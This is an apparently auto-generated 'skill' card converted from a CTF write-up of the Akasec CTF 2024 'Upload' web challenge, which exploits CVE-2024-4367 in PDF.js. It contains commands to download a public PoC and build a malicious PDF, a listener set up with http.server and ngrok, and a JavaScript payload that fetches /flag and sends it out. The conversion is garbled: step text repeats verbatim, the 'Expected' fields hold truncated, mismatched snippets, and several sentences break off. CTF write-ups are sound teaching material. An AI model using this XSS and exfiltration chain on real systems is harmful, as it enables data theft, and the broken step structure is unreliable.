---
id: challenge-upload-2fd19e
name: Upload
description: Solved by: @siunam 158 solves / 100 points Author: @S0nG0ku Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [upload, xss, akasec ctf 2024]
tools: [burpsuite, wget, python, file]
artifacts: [.txt, .zip, .jpg, .json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-d7697addbb1b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Upload

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-d7697addbb1b.json` (`TECH-78A47F562BF69F42`)
**Source validation:** `imported`

## When to use

- Upload
- xss
- Akasec CTF 2024

## Steps

### 1. Enumeration

Index page: Hmm... It seems empty in here. Let's try to create a new account via the "Signup" page: Upon signing up a new account, it redirected us to the "Login" page: After logging in, we'll met with the upload page: Uh... Let's try to upload a file for testing: Hmm... It only accepts .pdf format... Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /upload with form data parameter file. Now, let's try to upload a sample PDF file and see what will happen

```bash
┌[siunam♥Mercury]-(~/Downloads)-[2024.06.10|13:01:16(HKT)]
└> echo -n 'test' > test.txt
```

**Expected:** const express = require('express'); [...] const app = express(); [...] app.get('/flag', (req, res) => { let ip = req.connection.remoteAddress; if (ip === '127.0.0.1') { res.json({ flag: '<REDACTED_FLAG>' }); } else { res.status(403).json({ error: 'Access denied' }); } }); [...] ... [...] const bot = require("./bot") [...] app.post("/report", limit, async (req, res) => { const { url } = req.body; if (!url) { return res.status(400).send({ error: "Url is missing." }); } if (!RegExp(bot.urlRegex).te

### 2. Enumeration (command 2)

Index page: Hmm... It seems empty in here. Let's try to create a new account via the "Signup" page: Upon signing up a new account, it redirected us to the "Login" page: After logging in, we'll met with the upload page: Uh... Let's try to upload a file for testing: Hmm... It only accepts .pdf format... Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /upload with form data parameter file. Now, let's try to upload a sample PDF file and see what will happen

```bash
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:08:26(HKT)]
└> file upload.zip
upload.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:08:26(HKT)]
└> unzip upload.zip
Archive:  upload.zip
   creating: upload/
  inflating: upload/app.js
  inflating: upload/bot.js
  inflating: upload/Dockerfile
   creating: upload/img/
 extracting: upload/img/img.jpg
  inflating: upload/package-lock.json
  inflating: upload/package.json
   creating: upload/views/
  inflating: upload/views/bot.ejs
  inflating: upload/views/index.ejs
  inflating: upload/views/login.ejs
  inflating: upload/views/signup.ejs
  inflating: upload/views/upload.ejs
  inflating: upload/views/view.ejs
```

**Expected:** const express = require('express'); [...] const app = express(); [...] app.get('/flag', (req, res) => { let ip = req.connection.remoteAddress; if (ip === '127.0.0.1') { res.json({ flag: '<REDACTED_FLAG>' }); } else { res.status(403).json({ error: 'Access denied' }); } }); [...] ... [...] const bot = require("./bot") [...] app.post("/report", limit, async (req, res) => { const { url } = req.body; if (!url) { return res.status(400).send({ error: "Url is missing." }); } if (!RegExp(bot.urlRegex).te

### 3. Exploitation

Let's search for public exploit, like PoC (Proof-of-Concept)! By Googling the CVE ID, we can find this PoC: Let's download the PoC Python script! In that GitHub repository, the PoC usage is like this: Let's try to popup an alert box! Then upload it: Nice! We can confirm that this web application is vulnerable to CVE-2024-4367! Now, let's host a web server to receive the exfiltrated flag! To do so, I'll be using Python's http.server: Then, I'll use Ngrok to do port forwarding: Note: The Access-Co

```bash
python3 CVE-2024-4367.py "alert(document.domain)"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:42:30(HKT)] └> wget https://raw.githubusercontent.com/LOURC0D3/CVE-2024-4367-PoC/main/CVE-2024-4367.py [...] ... ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:47(HKT)] └> python3 CVE-2024-4367.py "alert(document.domain)" [+] Created malicious PDF file: poc.pdf [+] Open the file with the vulnerable application to trigger the exploit. ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:5

### 4. Exploitation (command 2)

Let's search for public exploit, like PoC (Proof-of-Concept)! By Googling the CVE ID, we can find this PoC: Let's download the PoC Python script! In that GitHub repository, the PoC usage is like this: Let's try to popup an alert box! Then upload it: Nice! We can confirm that this web application is vulnerable to CVE-2024-4367! Now, let's host a web server to receive the exfiltrated flag! To do so, I'll be using Python's http.server: Then, I'll use Ngrok to do port forwarding: Note: The Access-Co

```bash
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|14:16:11(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:42:30(HKT)] └> wget https://raw.githubusercontent.com/LOURC0D3/CVE-2024-4367-PoC/main/CVE-2024-4367.py [...] ... ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:47(HKT)] └> python3 CVE-2024-4367.py "alert(document.domain)" [+] Created malicious PDF file: poc.pdf [+] Open the file with the vulnerable application to trigger the exploit. ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:5

### 5. Exploitation (command 3)

Let's search for public exploit, like PoC (Proof-of-Concept)! By Googling the CVE ID, we can find this PoC: Let's download the PoC Python script! In that GitHub repository, the PoC usage is like this: Let's try to popup an alert box! Then upload it: Nice! We can confirm that this web application is vulnerable to CVE-2024-4367! Now, let's host a web server to receive the exfiltrated flag! To do so, I'll be using Python's http.server: Then, I'll use Ngrok to do port forwarding: Note: The Access-Co

```bash
fetch("/flag")
  .then(response => response.json())
  .then(data => {
    const flag = encodeURIComponent(JSON.stringify(data));
    return fetch(`?flag=${flag}`);
  })
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:42:30(HKT)] └> wget https://raw.githubusercontent.com/LOURC0D3/CVE-2024-4367-PoC/main/CVE-2024-4367.py [...] ... ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:47(HKT)] └> python3 CVE-2024-4367.py "alert(document.domain)" [+] Created malicious PDF file: poc.pdf [+] Open the file with the vulnerable application to trigger the exploit. ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:5

## Placeholders to review

`HKT`, `CVE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
